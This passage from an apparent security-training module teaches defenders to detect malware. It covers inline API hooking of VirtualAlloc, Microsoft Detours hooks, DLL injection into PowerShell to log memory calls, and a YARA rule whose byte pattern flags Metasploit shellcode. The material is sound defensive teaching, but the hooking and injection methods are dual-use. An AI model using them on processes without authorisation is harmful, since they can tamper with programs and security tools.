    [0x5]            : 0xffffba0737e6b628 : "csrss.exe" [Type: char *]
    [0x6]            : 0xffffba073767c628 : "winlogon.exe" [Type: char *]
    [0x7]            : 0xffffba0737ed27a8 : "services.exe" [Type: char *]
    [0x8]            : 0xffffba0737ed9768 : "lsass.exe" [Type: char *]
    [0x9]            : 0xffffba0738610628 : "svchost.exe" [Type: char *]
	<SNIP>
```

Just as the `KPROCESS` structure is embedded within the `EPROCESS` structure, the `KTHREAD` structure is embedded within the `ETHREAD` structure. It is located at offset `0x0` and is named `Tcb`, which stands for `Thread Control Block`.

```shell
lkd> dt _ETHREAD

nt!_ETHREAD
   +0x000 Tcb              : _KTHREAD
   +0x430 CreateTime       : _LARGE_INTEGER
   +0x438 ExitTime         : _LARGE_INTEGER
   +0x438 KeyedWaitChain   : _LIST_ENTRY
   +0x448 PostBlockList    : _LIST_ENTRY
   +0x448 ForwardLinkShadow : Ptr64 Void
   +0x450 StartAddress     : Ptr64 Void
   +0x458 TerminationPort  : Ptr64 _TERMINATION_PORT
   +0x458 ReaperLink       : Ptr64 _ETHREAD
   +0x458 KeyedWaitValue   : Ptr64 Void
   +0x460 ActiveTimerListLock : Uint8B
   +0x468 ActiveTimerListHead : _LIST_ENTRY
   +0x478 Cid              : _CLIENT_ID
   +0x488 KeyedWaitSemaphore : _KSEMAPHORE
   +0x488 AlpcWaitSemaphore : _KSEMAPHORE
   +0x4a8 ClientSecurity   : _PS_CLIENT_SECURITY_CONTEXT
   <SNIP>
```

Each `EPROCESS` structure contains a member called `ThreadListEntry`, which is a doubly linked list that holds all the kernel objects of the threads belonging to the process. Thus, we can use the list stored in the `@$processObjList` variable along with the `FromListEntry` function to retrieve the `ETHREAD` object of every thread across all active processes on the system.

```shell
lkd> dx @$processObjList.SelectMany(p => Debugger.Utility.Collections.FromListEntry(*(nt!_LIST_ENTRY*)&(p.ThreadListHead), "nt!_ETHREAD", "ThreadListEntry"))

    [0x0]            [Type: _ETHREAD]
    [0x1]            [Type: _ETHREAD]
    [0x2]            [Type: _ETHREAD]
    [0x3]            [Type: _ETHREAD]
    [0x4]            [Type: _ETHREAD]
    [0x5]            [Type: _ETHREAD]
    [0x6]            [Type: _ETHREAD]
    [0x7]            [Type: _ETHREAD]
    [0x8]            [Type: _ETHREAD]
    [0x9]            [Type: _ETHREAD]
    [0xa]            [Type: _ETHREAD]
	
	<SNIP>
```


# Intercepting Win32 & Native APIs

---

<div class="card bg-light">
    <div class="card-body">
				 <p class="mb-0">Let's navigate to the bottom of this section and click on "<code>Click here to spawn the target system!</code>". 
				   Then, let's RDP into the Target IP using the provided credentials. 
				   The vast majority of the actions/commands covered from this point up to end of this section can be replicated inside the target, offering a more comprehensive grasp of the topics presented. </p>
    </div>
</div>

<u>Within the test VM, we can locate the compiled sample program, and tools at the following paths:</u>

- **VirtualAllocHook Visual Studio Project**: `C:\Low-Level-Detectability\Defensive-Artifacts\VirtualAllocHook`
- **VirtualAllocHook.exe**: `C:\Low-Level-Detectability\Tools\VirtualAllocHook.exe`
- **VirtualAllocHookDetours Visual Studio Project**: `C:\Low-Level-Detectability\Defensive-Artifacts\VirtualAllocHookDetours`
- **VirtualAllocHookDetours.exe**: `C:\Low-Level-Detectability\Tools\VirtualAllocHookDetours.exe`
- **DbgView++**: `C:\Low-Level-Detectability\Tools\Debugviewpp.exe`
- **LogMeIn.exe**: `C:\Low-Level-Detectability\Challenges\LogMeIn.exe`
- **LazyInjector.exe**: `C:\Low-Level-Detectability\Challenges\LazyInjector.exe`

---

Function call interception, also known as function hooking, is a common practice in many Endpoint Security solutions, such as EDRs, operating telemetry sources, and/or detection methods at the Windows user-mode level. This method allows for the inspection and analysis of function calls emitted by a program before the operating system kernel processes them. Thus, function arguments can be inspected to see if they contain any suspicious elements.

Consider a piece of malware that statically embeds a malicious payload. It would be immediately flagged by antivirus software, which can easily analyze its contents and identify signature patterns revealing its malicious nature. Now consider the same malware dynamically retrieving the payload, such as a shellcode or a malicious DLL, and loading it directly into memory using reflective techniques. Since the payload never touches the disk and everything takes place in memory, antivirus software typically cannot inspect it and is unlikely to detect it.

Function call interception favors the detection of the latter scenario as it allows for the analysis of a process's API calls. The disk-evasive malware will need to invoke functions to `allocate virtual memory` or `heap space` to store its payload, call functions to `connect to a remote server` and `retrieve the payload`, call functions to modify its access rights to memory areas in order to make them `executable`, and so on. Another interesting case is when the malware loads its encrypted payload into memory to bypass signature detection mechanisms; once again, it will call functions to allocate and execute its payload at `post-decryption` time. It is evident that intercepting these functions will help us better understand what malware is doing.

The purpose is pretty simple: locating functions of interest, intercepting them once they are called, and redirecting them to our own predefined functions that will analyze their arguments. If we identify nothing suspicious, we resume the program execution, as if nothing happened, by calling the original function that was intended to be called; otherwise, we terminate the program execution suspecting it to be malicious.

The most common Win32 API interception methods are `inline API hooking` and `Import Address Table (IAT)` hooking. This section will cover the first one.

---

### Manual implementation of inline API hooking

Function hooking involves manually resolving the address of the target routine and `overwriting its prologue` with an unconditional jump to a trampoline function.

Let's take the following code as an example, which calls the `VirtualAlloc` function to allocate `4 kB` of virtual memory space, copies data into it, and then frees the allocated space.

```cpp
#include <Windows.h>
#include <iostream>

int main() {
    size_t memSize = 4096;

    // Allocating 2 KB of virtual memory
    LPVOID pMemory = VirtualAlloc(nullptr, memSize, MEM_COMMIT | MEM_RESERVE, PAGE_READWRITE);

    if (pMemory != nullptr) {

        // Data to copy
        const char* dummyData = "Hack The Box";

        // Copying data into the allocated memory
        memcpy(pMemory, dummyData, strlen(dummyData) + 1);

        // Displaying the contents of the allocated memory
        std::cout << "Contents of allocated memory: " <<  (unsigned char*)(pMemory) << std::endl;

        // Freeing the previously allocated memory
        VirtualFree(pMemory, 0, MEM_RELEASE);
    }

    return 0;
}
```

The following diagram illustrates our goal: every call to the `VirtualAlloc` function will be `unconditionally` redirected to a custom `HookedVirtualAlloc` function, which will intercept the call and give us access to its parameters.

![Diagram showing function call flow before and after a hook is installed. Before: kernel32!VirtualAlloc directly invokes kernelbase!VirtualAlloc. After: kernel32!VirtualAlloc invokes HookedVirtualAlloc, which then calls kernelbase!VirtualAlloc.](images/module-311-021.png)

We begin by defining a function pointer type, `VirtualAllocFunc`, that matches the prototype of [`VirtualAlloc`](https://learn.microsoft.com/en-us/windows/win32/api/memoryapi/nf-memoryapi-virtualalloc). This allows us to later call the original function safely. We also declare the `HookedVirtualAlloc` function, which will serve as our custom hook to intercept and analyze calls to `VirtualAlloc`.

```cpp
using VirtualAllocFunc = LPVOID(WINAPI*)(LPVOID, SIZE_T, DWORD, DWORD);
LPVOID WINAPI HookedVirtualAlloc(LPVOID, SIZE_T, DWORD, DWORD);
```

The `setHookOnVirtualAlloc` function sets up a hook by overwriting the beginning of `VirtualAlloc` with a jump to `HookedVirtualAlloc`. It first makes the function memory writable using `VirtualProtect`, then builds a 12-byte instruction sequence: `mov rax, <HookedVirtualAlloc>` followed by `jmp rax`. This ensures an unconditional jump to the hook function. The address is inserted dynamically, the sequence is written over the original prologue, and the original protection is then restored.

```cpp
VOID setHookOnVirtualAlloc() {

    VirtualProtect(originalVirtualAlloc, sizeof(LPVOID), PAGE_EXECUTE_READWRITE, &oldProtect);

    // Opcode for the incoditionnal jump to HookedVirtualAlloc whose address is stored in RAX
    uint8_t absJumpInstructions[] =
    {
        // mov rax, HookedVirtualAlloc address (48 B8 HookedVirtualAlloc)
        // jmp rax (FF E0)

        0x48, 0xB8, 
        0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, // Address placeholder - the address is 8 bytes long (64 bits)
        0xFF, 0xE0 

    };

    uint64_t HookedVirtualAllocAddr = (uint64_t)(HookedVirtualAlloc); // Address of HookedVirtualAlloc

    memcpy(&absJumpInstructions[2], &HookedVirtualAllocAddr, sizeof(HookedVirtualAllocAddr));

    memcpy(originalVirtualAlloc, absJumpInstructions, sizeof(absJumpInstructions));

    VirtualProtect(originalVirtualAlloc, sizeof(LPVOID), oldProtect, &oldProtect);
}
```

The `restoringOriginalVirtualAlloc` function removes the hook by restoring the original first 12 bytes of the `VirtualAlloc` function. It first makes the memory writable with `VirtualProtect`, copies back the saved original bytes using `memcpy`, and then restores the original memory protection. This function will be called to remove the hook before calling the original `VirtualAlloc` function in order to avoid recursion.

```cpp
// Function for restoring the original 12 first bytes for the VirtualAlloc function
VOID restoringOriginalVirtualAlloc() {

    VirtualProtect(originalVirtualAlloc, sizeof(LPVOID), PAGE_EXECUTE_READWRITE, &oldProtect);

    memcpy(originalVirtualAlloc, originalBytes, sizeof(originalBytes));

    VirtualProtect(originalVirtualAlloc, sizeof(LPVOID), oldProtect, &oldProtect);
}
```

The `HookedVirtualAlloc` function first formats and outputs a debug message showing the parameters of the call. It then temporarily removes the hook by calling `restoringOriginalVirtualAlloc` to avoid recursive hooking when calling the original `VirtualAlloc`. After invoking the original function with the same parameters, it reinstalls the hook by calling `setHookOnVirtualAlloc` and finally returns the result.

<div class="card bg-light">
    <div class="card-body">
	  <p class="mb-0"><a href=""><code>OutputDebugStringA</code></a> sends a string to the debugger attached to the calling process. If the process is not being debugged through <code>WinDbg</code>, the message is typically captured by tools like <code>DbgView++</code>, which listen for debug output via the system’s debugger interface and display it in real time. Although <code>DbgView++</code> does not provide features like breakpoints or single-stepping, its ability to monitor and display debug output makes it a useful diagnostic tool. We will often use this API to display data collected from hooks.
<br><br>
When the process is launched from <code>WinDbg</code> using <i>File → Start Debugging → Launch Executable</i>, the output from <code>OutputDebugStringA</code> is routed directly WinDbg.
</p>
    </div>
</div>

In the following example, `OutputDebugStringA` is used to send to `DbgView++` the parameters captured by the hook on the `VirtualAlloc` function. The arguments are formatted using `snprintf` before being sent.

```cpp
LPVOID WINAPI HookedVirtualAlloc(LPVOID lpAddress, SIZE_T dwSize, DWORD flAllocationType, DWORD flProtect)
{
    char debugMessage[512];
    snprintf(debugMessage, sizeof(debugMessage),
        "[HookedVirtualAlloc] lpAddress: 0x%p, dwSize: 0x%zx, flAllocationType: 0x%08X, flProtect: 0x%08X",
        lpAddress, dwSize, flAllocationType, flProtect);

    OutputDebugStringA(debugMessage);

    restoringOriginalVirtualAlloc();  // Restore the original VirtualAlloc before calling it

    LPVOID result = originalVirtualAlloc(lpAddress, dwSize, flAllocationType, flProtect);

    setHookOnVirtualAlloc();  // Reinstall the hook after the original call

    return result;
}
```

The `main` function begins by saving the original first bytes of `VirtualAlloc` into `originalBytes`. It then installs the hook by calling `setHookOnVirtualAlloc`. After that, it calls `VirtualAlloc`, which is now hooked, to allocate memory. If the allocation succeeds, it prints the starting address of the allocated memory before exiting.

```cpp
int main()
{
    memcpy(originalBytes, originalVirtualAlloc, sizeof(originalBytes));
  
    setHookOnVirtualAlloc();

    // Calling the hooked function
    LPVOID startAddress = VirtualAlloc(NULL, 0x1000, MEM_COMMIT | MEM_RESERVE, PAGE_READWRITE);

    if (startAddress != nullptr) {
        printf("Allocated memory start address: %p", startAddress);
    }

    return 0;
}
```

Once `VirtualAlloc` is invoked, `DbgViewer++` displays the messages that were received from `OutputDebugStringA` within `HookedVirtualAlloc`, showing the intercepted four arguments:

![Command Prompt and DebugView++ windows. Command Prompt shows memory allocation addresses from cHook.exe. DebugView++ logs HookedVirtualAlloc calls with details like lpAddress, dwSize, and process exit codes.](images/module-311-022.png)

That means the execution flow of `VirtualAlloc` has been successfully intercepted and correctly redirected to our trampoline function.

Let's run the program from WinDbg (`File` -> `Start debugging` -> `Launch executable` -> `Open C:\Low-Level-Detectability\Compiled\VirtualAllocHook.exe`) and see what happens. At process start, we clearly see that `kernel32!VirtualAllocStub` is intact and redirects to `VirtualAlloc` within `kernelbase.dll`:

```shell
0:000> u kernel32!VirtualAllocStub l2
KERNEL32!VirtualAllocStub:
00007ffc`a61a8c90 48ff25919b0600  jmp     qword ptr [KERNEL32!_imp_VirtualAlloc (00007ffc`a6212828)]
00007ffc`a61a8c97 cc              int     3
```

We resume the program's execution with `g` until it terminates and gives us control back. WinDbg also shows the debugging output emanating from `OutputDebugStringA`:

```shell
0:000> g

[HookedVirtualAlloc] lpAddress: 0x0000000000000000, dwSize: 0x1000, flAllocationType: 0x00003000, flProtect: 0x00000004ModLoad: 00007ffc`a2af0000 00007ffc`a2b02000   C:\Windows\SYSTEM32\kernel.appcore.dll
ModLoad: 00007ffc`a5590000 00007ffc`a562e000   C:\Windows\System32\msvcrt.dll
ModLoad: 00007ffc`a5a10000 00007ffc`a5b36000   C:\Windows\System32\RPCRT4.dll
ntdll!RtlUserThreadStart:
00007ffc`a7582680 4883ec78        sub     rsp,78h
```

We then disassemble `kernel32!VirtualAllocStub`, and it becomes clear that `VirtualAllocStub` has been hooked. We can see that the function prologue has been replaced with our custom bytes, which now perform a redirection to `VirtualAllocHook!HookedVirtualAlloc` through an unconditional jump:

```shell
0:001> u kernel32!VirtualAllocStub

KERNEL32!VirtualAllocStub:
00007ffc`a61a8c90 48b890118ab7f67f0000 mov rax,offset VirtualAllocHook!HookedVirtualAlloc (00007ff6`b78a1190)
00007ffc`a61a8c9a ffe0            jmp     rax
```

We can track where the hook leads by examining the instructions of the functions to which the jump is redirecting:

```shell
0:001> u VirtualAllocHook!HookedVirtualAlloc

VirtualAllocHook!HookedVirtualAlloc [C:\Low-Level-Detectability\Defensive-Artifacts\VirtualAllocHook\src\main.cpp @ 57]:
00007ff6`b78a1190 4053            push    rbx
00007ff6`b78a1192 55              push    rbp
00007ff6`b78a1193 56              push    rsi
00007ff6`b78a1194 57              push    rdi
00007ff6`b78a1195 4881ec58020000  sub     rsp,258h
00007ff6`b78a119c 488b055d3e0000  mov     rax,qword ptr [VirtualAllocHook!__security_cookie (00007ff6`b78a5000)]
00007ff6`b78a11a3 4833c4          xor     rax,rsp
00007ff6`b78a11a6 4889842440020000 mov     qword ptr [rsp+240h],rax
```

---

## Using the Microsoft Detours Interface

Hooking functions in a hard-coded manner works well and is fun to achieve. It has helped us understand how function hooking works from a low-level and programmatic perspective. However, there is a more efficient way to accomplish the same task with less code and more quickly: by using the [`Microsoft Detours`](https://github.com/microsoft/Detours) library. Microsoft Detours is an open-source library developed by Microsoft that enables the interception and modification of a function's execution flow.

Detours will be used to achieve the same goal: hooking Win32 API functions at different abstraction levels, including the `Kernel32` or `Kernelbase` layer, as well as the `Ntdll` layer.

To use Detours in interception DLLs, we need to specify to the linker the paths to both the headers and libraries folders. Both are located within the `C:\Low-Level-Detectability\Dependencies` directory.

Project properties can be opened by right-clicking on the project and selecting "`Properties`" (the last option). We can add `C:\Low-Level-Detectability\Dependencies\include` under `C/C++` → `Additional Include Directories`.

![Property Pages for "VirtualAllocHookDetours" in Visual Studio. Configuration set to Active(Release), Platform to Active(x64). C/C++ section shows "Additional Include Directories" with path C:\Low-Level-Detectability\Dependencies\include highlighted.](images/module-311-024.png)

`C:\Low-Level-Detectability\Dependencies\lib` should be added under `Linker` → `General` → `Additional Library Directories`.

![Property Pages for "VirtualAllocHookDetours" in Visual Studio. Configuration set to Active(Release), Platform to Active(x64). Linker General section shows "Additional Library Directories" with path C:\Low-Level-Detectability\Dependencies\lib highlighted.](images/module-311-023.png)

Once set up, intercepting `VirtualAlloc` using Detours can be achieved as follows. Note that the Visual Studio project `VirtualAllocHookDetours` contains all the code demonstrated here.

```cpp
#include <Windows.h>
#include <detours/detours.h>
#include <iostream>
#include <WinUser.h>

#pragma comment(lib, "detours.lib")

// VirtualAlloc prototype
typedef LPVOID(WINAPI* VirtualAlloc_)(LPVOID lpAddress, SIZE_T dwSize, DWORD flAllocationType, DWORD flProtect);

// Original VirtualAlloc
VirtualAlloc_ OriginalVirtualAlloc = VirtualAlloc;

LPVOID WINAPI HookedVirtualAlloc(LPVOID lpAddress, SIZE_T dwSize, DWORD flAllocationType, DWORD flProtect) {

    char debugMessage[512];
    snprintf(debugMessage, sizeof(debugMessage),
        "[HookedVirtualAlloc] lpAddress: 0x%p, dwSize: 0x%zx, flAllocationType: 0x%08X, flProtect: 0x%08X",
        lpAddress, dwSize, flAllocationType, flProtect);
    OutputDebugStringA(debugMessage);

    // Calling the original VirtualAlloc function
    LPVOID result = OriginalVirtualAlloc(lpAddress, dwSize, flAllocationType, flProtect);

    return result;
}

int main() {

    // Beginning a new transaction for attaching the detour
    DetourTransactionBegin();

    // Specifying the thread to update (i.e. Calling thread)
    DetourUpdateThread(GetCurrentThread()); 

    // Attaching the hook to the VirtualAlloc function
    DetourAttach(&(PVOID&)OriginalVirtualAlloc, HookedVirtualAlloc);

    // Committing the transaction
    DetourTransactionCommit();

    // Allocating 4096 bytes of memory using VirtualALloc
    LPVOID allocatedMemory = VirtualAlloc(NULL, 4096, MEM_COMMIT, PAGE_EXECUTE_READWRITE);
    if (allocatedMemory != NULL) {
        printf("Allocated memory block starts at %p\n", allocatedMemory);
        VirtualFree(allocatedMemory, 0, MEM_RELEASE);
    }
    else {
        printf("Error while allocating memory!");
    }

    // (again) Beginning a new transaction for detaching the detour
    DetourTransactionBegin();

    // Specifying the thread we want to update 
    DetourUpdateThread(GetCurrentThread());

    // Detaching the hook from the VirtualAlloc function, VirtualAlloc is no longer hooked
    DetourDetach(&(PVOID&)OriginalVirtualAlloc, HookedVirtualAlloc);

    // Committing the transaction
    DetourTransactionCommit();

    return 0;
}
```

Once `VirtualAllocHookDetours.exe` is launched, we can clearly see that the call to `VirtualAlloc` is successfully intercepted, and its arguments are displayed on `DebugView++`:

![Command Prompt and DebugView++ windows. Command Prompt shows memory block start addresses from VirtualAllocHookDetours.exe. DebugView++ logs HookedVirtualAlloc calls with details like lpAddress, dwSize, and process exit codes.](images/module-311-025.png)

---
## Using GetProcAddress & Hooking through an Injected DLL 

#### GetProcAddress

[GetProcAddress](https://learn.microsoft.com/en-us/windows/win32/api/libloaderapi/nf-libloaderapi-getprocaddress) is a Win32 API function that retrieves the memory address of any exported function from a module (such as a DLL) loaded into the process. It takes two parameters: a `handle` to the target module and the `name` of the function whose address needs to be resolved. The function returns a pointer to the specified function.

```cpp
FARPROC GetProcAddress(
  [in] HMODULE hModule,
  [in] LPCSTR  lpProcName
);
```

This routine is particularly useful as it allows `resolving the addresses of undocumented functions` that are not included in header files. It also enables casting them to undocumented prototypes sourced from references such as `NtDoc`, making them usable and invokable.

In the following example, we resolve the addresses of five functions: `AmsiScanBuffer`, `CreateFileW`, `ReadFile`, `NtWriteVirtualMemory`, and `NtCreateThreadEx`, from three different modules: `amsi.dll` (the DLL that implements the [Microsoft Antimalware Scan Interface](https://learn.microsoft.com/en-us/windows/win32/amsi/antimalware-scan-interface-portal)), `kernelbase.dll`, and `ntdll.dll`. The last two functions are undocumented but are exported by `ntdll.dll` as they are invoked by higher-level APIs.

```cpp
#include <Windows.h>
#include <iostream>

int main() {
    HMODULE hAmsi = LoadLibraryA("amsi.dll");
    HMODULE hKernelBase = LoadLibraryA("kernelbase.dll");
    HMODULE hNtdll = LoadLibraryA("ntdll.dll");

    if (!hAmsi || !hKernelBase || !hNtdll) {
        printf("Failed to load one or more libraries.\n");
        return 1;
    }

    PVOID addrAmsiScanBuffer       = GetProcAddress(hAmsi, "AmsiScanBuffer");
    PVOID addrCreateFileW          = GetProcAddress(hKernelBase, "CreateFileW");
    PVOID addrReadFile             = GetProcAddress(hKernelBase, "ReadFile");
    PVOID addrNtWriteVirtualMemory = GetProcAddress(hNtdll, "NtWriteVirtualMemory");
    PVOID addrNtCreateThreadEx     = GetProcAddress(hNtdll, "NtCreateThreadEx");

    printf("AmsiScanBuffer address:        0x%p\n", addrAmsiScanBuffer);
    printf("CreateFileW address:           0x%p\n", addrCreateFileW);
    printf("ReadFile address:              0x%p\n", addrReadFile);
    printf("NtWriteVirtualMemory address:  0x%p\n", addrNtWriteVirtualMemory);
    printf("NtCreateThreadEx address:      0x%p\n", addrNtCreateThreadEx);

    return 0;
}
```

Once the program is compiled and executed, the resolved address of each of the targeted functions is clearly displayed:

```shell
C:\Users\Administrator>C:\Low-Level-Detectability\Defensive-Artifacts\x64\Release\GetProcAddr.exe
AmsiScanBuffer address:        0x00007FFCBB6B3860
CreateFileW address:           0x00007FFCCD515F80
ReadFile address:              0x00007FFCCD515710
NtWriteVirtualMemory address:  0x00007FFCCF9ED790
NtCreateThreadEx address:      0x00007FFCCF9EE880
```

---
#### Injecting a DLL onto PowerShell

<div class="card bg-light">
    <div class="card-body">
        <p class="mb-0">In the following example, the exercise is also to create a Dynamic Link Library project in Visual Studio and compile it yourself. Feel free to refer to the "Introduction" section of the module for detailed instructions on how to create and build a DLL.</p>
    </div>
</div>

To hook system calls in a process using Detours, it is preferable to `use a DLL` that injects into the target process and installs hooks on the system calls of interest. Here we will see how to craft and inject a DLL into `powershell.exe` to intercept and log its calls to `NtAllocateVirtualMemory` to `NtWriteVirtualMemory` in order to monitor each memory allocation or write operation.

We will begin by declaring the function prototypes for [`NtAllocateVirtualMemory`](https://ntdoc.m417z.com/ntallocatevirtualmemory) and [`NtWriteVirtualMemory`](https://ntdoc.m417z.com/ntwritevirtualmemory), using their definitions as specified in the NtDoc reference. 

```cpp
#include <windows.h>
#include <detours/detours.h>
#include <iostream>

#pragma comment(lib, "detours.lib")

typedef NTSTATUS(NTAPI* pNtAllocateVirtualMemory)(
    HANDLE ProcessHandle,
    PVOID* BaseAddress,
    ULONG_PTR ZeroBits,
    PSIZE_T RegionSize,
    ULONG AllocationType,
    ULONG Protect
    );

typedef NTSTATUS(NTAPI* pNtWriteVirtualMemory)(
    HANDLE ProcessHandle,
    PVOID BaseAddress,
    PVOID Buffer,
    ULONG NumberOfBytesToWrite,
    PULONG NumberOfBytesWritten
    );

// Pointers to the original NtAllocateVirtualMemory and NtWriteVirtualMemory functions are initialized to null.

pNtAllocateVirtualMemory OriginalNtAllocateVirtualMemory = nullptr;
pNtWriteVirtualMemory OriginalNtWriteVirtualMemory = nullptr;
```

Next, we implement `HookedNtAllocateVirtualMemory` and `HookedNtWriteVirtualMemory`, which will capture their parameters and output them to `DbgView++` via the `OutputDebugStringA` API.

```cpp
NTSTATUS NTAPI HookedNtAllocateVirtualMemory(
    HANDLE ProcessHandle,
    PVOID* BaseAddress,
    ULONG_PTR ZeroBits,
    PSIZE_T RegionSize,
    ULONG AllocationType,
    ULONG Protect
)
{
    char msg[512];
    snprintf(msg, sizeof(msg),
        "[HookedNtAllocateVirtualMemory] Process: %p, BaseAddress: %p, RegionSize: %llu, AllocationType: 0x%X, Protect: 0x%X\n",
        ProcessHandle, BaseAddress ? *BaseAddress : nullptr, RegionSize ? *RegionSize : 0, AllocationType, Protect);
    OutputDebugStringA(msg);

    return OriginalNtAllocateVirtualMemory(ProcessHandle, BaseAddress, ZeroBits, RegionSize, AllocationType, Protect);
}

NTSTATUS NTAPI HookedNtWriteVirtualMemory(
    HANDLE ProcessHandle,
    PVOID BaseAddress,
    PVOID Buffer,
    ULONG NumberOfBytesToWrite,
    PULONG NumberOfBytesWritten
)
{
    char msg[512];
    snprintf(msg, sizeof(msg),
        "[HookedNtWriteVirtualMemory] Process: %p, BaseAddress: %p, NumberOfBytesToWrite: %lu\n",
        ProcessHandle, BaseAddress, NumberOfBytesToWrite);
    OutputDebugStringA(msg);

    return OriginalNtWriteVirtualMemory(ProcessHandle, BaseAddress, Buffer, NumberOfBytesToWrite, NumberOfBytesWritten);
}
```

The DLL main function is responsible solely for installing the hooks on `NtAllocateVirtualMemory` and `NtWriteVirtualMemory` by redirecting them to `HookedNtAllocateVirtualMemory` and `HookedNtWriteVirtualMemory` respectively. The addresses of both system calls are resolved using `GetProcAddress`. The hooks are installed using the Microsoft Detours functions, as demonstrated earlier.

```cpp
HMODULE ntdll;

BOOL APIENTRY DllMain(HMODULE hModule,
    DWORD  ul_reason_for_call,
    LPVOID lpReserved)
{
    switch (ul_reason_for_call)
    {
    case DLL_PROCESS_ATTACH:

        DisableThreadLibraryCalls(hModule);

        ntdll = GetModuleHandle(L"ntdll.dll");
        if (!ntdll)
            return FALSE;

        OriginalNtAllocateVirtualMemory = (pNtAllocateVirtualMemory)GetProcAddress(ntdll, "NtAllocateVirtualMemory");

        OriginalNtWriteVirtualMemory = (pNtWriteVirtualMemory)GetProcAddress(ntdll, "NtWriteVirtualMemory");
        if (!OriginalNtAllocateVirtualMemory || !OriginalNtWriteVirtualMemory)
            return FALSE;

        DetourTransactionBegin();
        DetourUpdateThread(GetCurrentThread());

        DetourAttach(&(PVOID&)OriginalNtAllocateVirtualMemory, HookedNtAllocateVirtualMemory);
        DetourAttach(&(PVOID&)OriginalNtWriteVirtualMemory, HookedNtWriteVirtualMemory);

        DetourTransactionCommit();

        break;

    case DLL_PROCESS_DETACH:
        DetourTransactionBegin();
        DetourUpdateThread(GetCurrentThread());

        DetourDetach(&(PVOID&)OriginalNtAllocateVirtualMemory, HookedNtAllocateVirtualMemory);
        DetourDetach(&(PVOID&)OriginalNtWriteVirtualMemory, HookedNtWriteVirtualMemory);

        DetourTransactionCommit();
        break;

    case DLL_THREAD_ATTACH:
    case DLL_THREAD_DETACH:
        break;
    }
    return TRUE;
}
```

Once the DLL is compiled, it is injected into a running `powershell.exe` process whose PID has been obtained beforehand.

```shell
C:\Users\Administrator>InjectDll /run /pid 7032 /dllpath C:\Low-Level-Detectability\Defensive-Artifacts\x64\Release\test.dll
[*] Injecting main DLL...
[+] DLL successfully loaded
[+] Injection successful
```

Once injected, every invocation of the two system calls by `powershell.exe` is logged by `DbgView++`.

![PowerShell and Command Prompt windows. PowerShell shows active TCP connections. Command Prompt logs successful DLL injection into process 7032. DebugView++ displays logs for powershell.exe with HookedNtAllocateVirtualMemory details, including BaseAddress and RegionSize.](images/module-311-026.png)

Now that we have seen how Detours simplifies the task of installing hooks and how hooking can be achieved from a DLL perspective, let us explore how this mechanism can be combined with YARA rules for pattern recognition in intercepted buffers.


# Using the YARA C API for Pattern Identification

---

<div class="card bg-light">
    <div class="card-body">
				 <p class="mb-0">Let's navigate to the bottom of this section and click on "<code>Click here to spawn the target system!</code>". 
				   Then, let's RDP into the Target IP using the provided credentials. 
				   The vast majority of the actions/commands covered from this point up to end of this section can be replicated inside the target, offering a more comprehensive grasp of the topics presented. </p>
    </div>
</div>

<u>Within the test VM, we can locate the compiled sample program, and tools at the following paths:</u>

- **yaradll Visual Studio Project**: ``C:\Low-Level-Detectability\Defensive-Artifacts\yaradll``
- **yaradll.dll**: `C:\Low-Level-Detectability\Compiled\yaradll.dll`
- **NtHook Visual Studio Project**: ``C:\Low-Level-Detectability\Defensive-Artifacts\NtHook``
- **NtHook.dll**: ``C:\Low-Level-Detectability\Compiled\NtHook.dll``

---

In previous modules, we analyzed the Metasploit shellcode to identify a generic pattern that could help us detect it. A well-known open-source project takes this concept much further: `YARA rules`, which provide a powerful and flexible way to define and detect patterns in files or memory.

YARA rules are an essential tool in malware analysis and intrusion detection. They define conditions based on patterns (like text strings, hex values, or regular expressions) to identify matching files, processes, or behaviors. Written in a dedicated syntax, YARA rules often include metadata for context. When a rule matches, it can trigger actions such as alerts or logging.

Elastic Labs maintains an [open-source repository](https://github.com/elastic/protections-artifacts/) with numerous YARA rules for detecting various malicious artifacts. We can also create our own YARA rules to identify specific patterns.

Let's take the following rule as an example, taken from the [Windows\_Trojan\_Metasploit.yar](https://github.com/elastic/protections-artifacts/blob/main/yara/rules/Windows_Trojan_Metasploit.yar) file. This rule is designed to detect Metasploit artifacts:

```yara
rule Windows_Trojan_Metasploit_a91a6571 {
    meta:
        author = "Elastic Security"
        id = "a91a6571-ae2d-4ab4-878b-38b455f42c01"
        fingerprint = "e372484956eab80e4bf58f4ae1031de705cb52eaefa463aa77af7085c463638d"
        creation_date = "2022-06-08"
        last_modified = "2022-09-29"
        threat_name = "Windows.Trojan.Metasploit"
        reference_sample = "ff7795edff95a45b15b03d698cbdf70c19bc452daf4e2d5e86b2bbac55494472"
        severity = 100
        arch_context = "x86"
        scan_context = "file, memory"
        license = "Elastic License v2"
        os = "windows"
    strings:
        $a = { FC 48 83 E4 F0 E8 CC 00 00 00 41 51 41 50 52 48 31 D2 51 56 65 48 8B 52 60 48 8B 52 18 48 8B 52 }
    condition:
        all of them
}
```

We are going to cover some of the sections of the rule, starting with:

- The `meta` section provides rule-specific metadata such as the author, rule ID, signature, creation date, targeted OS, and threat name.

- The `strings` section defines the byte patterns that must be matched for a Metasploit artifact to be detected. Just like in our earlier analysis, these patterns represent specific byte sequences characteristic of Metasploit payloads. Including multiple such patterns helps improve detection accuracy.

- The `condition` section specifies the logic that determines whether a match occurs. It can require a combination of patterns to confirm the presence of an artifact. In this case, the rule is quite simple: it triggers a match if the pattern defined in `$a` is found.

YARA rules are powerful and widely used detection tools that offer a C API. This library allows us load and compile rules, create a scanner from them, and scan different data sources such as processes, memory dumps, or intercepted buffers.

---

## Using YARA as a DLL

From now on, we will use YARA through a DLL that will also be injected and will provide interfaces (exported functions) that we can work with from our defensive interfaces. The Visual Studio project `yaradll` implements this DLL. It uses the [YARA C API](https://yara.readthedocs.io/en/stable/capi.html), abstracting its mechanisms, which can sometimes be complex.

The DLL exports the `ScanMemoryBuffer` function, which analyzes a buffer with a set of compiled YARA rules. It takes as input parameters the buffer address and its size. Since it is exported by `yaradll.dll`, this function can be used by any DLL that imports it.

```cpp
extern "C" __declspec(dllexport) BOOL ScanMemoryBuffer(const unsigned char* buffer, size_t buffer_size, BOOL* ruleMatched) {

  <SNIP>
  
}
```

The YARA rules used are located in `C:\Low-Level-Detectability\protections-artifacts\rules`. They are sourced from the [`protection-artifacts`](https://github.com/elastic/protections-artifacts) repository by Elastic Security.

The `InitYara` function is responsible for loading and compiling all the rules contained in this folder so they can later be used to scan a buffer. `InitYara` is called from `StartYara`.

```cpp
extern "C" __declspec(dllexport) BOOL StartYara(const char* customRulesPath) {
